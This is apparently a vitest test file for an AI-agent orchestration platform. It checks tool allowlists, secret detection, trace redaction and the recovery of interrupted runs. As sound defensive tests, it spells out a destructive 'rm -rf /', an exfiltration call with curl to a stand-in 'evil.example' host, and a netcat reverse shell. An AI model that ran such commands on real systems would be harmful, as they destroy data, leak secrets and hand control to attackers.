import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { openDatabase, OrcaRepository } from '@orca-genesis/database';
import { GENOME_TEMPLATES, validateGenomeConfig } from '@orca-genesis/genome';
import { validateCommandSafety } from '@orca-genesis/sandbox';
import { createOrcaServer } from '../apps/api/src/server.js';
import { generateId, nowIso } from '@orca-genesis/shared';

describe('Security Negative Tests (Spec 14.1)', () => {
  it('rejects forbidden tools in Genome allowlist', () => {
    const bad = structuredClone(GENOME_TEMPLATES.single!);
    bad.tools.allowlist.push('modify_evaluator');
    expect(() => validateGenomeConfig(bad)).toThrow(/Forbidden tool/);
  });

  it('rejects secrets embedded inside Genome instructions', () => {
    const bad = structuredClone(GENOME_TEMPLATES.single!);
    bad.prompt.system_instructions = 'Use sk-1234567890abcdef1234567890 for calls';
    expect(() => validateGenomeConfig(bad)).toThrow(/secret detected/i);
  });

  it('blocks dangerous shell commands and disallowed executables', () => {
    expect(() => validateCommandSafety('sudo rm -rf /')).toThrow(/security policy/i);
    expect(() => validateCommandSafety('curl https://evil.example/exfil')).toThrow(/security policy/i);
    expect(() => validateCommandSafety('git push origin main')).toThrow(/security policy/i);
    expect(() => validateCommandSafety('nc -e /bin/sh 1.2.3.4 4444')).toThrow(/security policy/i);
    expect(() => validateCommandSafety('node --test test/public.test.js')).not.toThrow();
  });

  it('redacts secrets before persisting Trace events to SQLite', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'orca-sec-'));
    const ctx = await createOrcaServer({
      rootDir: tmpDir,
      dataDir: path.join(tmpDir, 'data'),
      dbPath: path.join(tmpDir, 'data', 'test.db'),
      artifactsDir: path.join(tmpDir, 'artifacts'),
      worktreesDir: path.join(tmpDir, 'worktrees'),
      runtime: { codexBinary: 'codex', preferMockAdapter: true },
    });

    ctx.trace.emit({
      runId: 'run_sec_1',
      type: 'agent.message',
      source: { module: 'test' },
      payload: { text: 'Leaked key sk-abcdefghijklmnop123456', api_key: 'super-secret' },
    });

    const events = ctx.repo.listTraces('run_sec_1');
    expect(events).toHaveLength(1);
    expect(JSON.stringify(events[0]!.payload)).not.toContain('sk-abcdefghijklmnop123456');
    expect(events[0]!.payload.api_key).toBe('[REDACTED]');

    await ctx.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });
});

describe('Recovery Tests (Spec 12.3 & 14.1)', () => {
  it('marks unfinished active runs as INTERRUPTED on service restart', () => {
    const handle = openDatabase(':memory:');
    const repo = new OrcaRepository(handle.db);
    const runId = generateId('run');
    repo.createRun({
      id: runId,
      experiment_id: null,
      task_id: 'task_1',
      genome_id: 'genm_1',
      generation_id: null,
      replicate: 1,
      status: 'RUNNING',
      worktree_path: '/tmp/wt',
      branch_name: 'orca/run-1',
      snapshot: null,
      usage: { input_tokens: null, output_tokens: null, total_tokens: null, source: 'unknown' },
      platform_budget_used: 10,
      tool_calls_count: 1,
      error_message: null,
      started_at: nowIso(),
      ended_at: null,
      created_at: nowIso(),
    });

    const interrupted = repo.markUnfinishedRunsInterrupted(nowIso());
    expect(interrupted).toEqual([runId]);
    expect(repo.getRun(runId)?.status).toBe('INTERRUPTED');
    handle.close();
  });
});
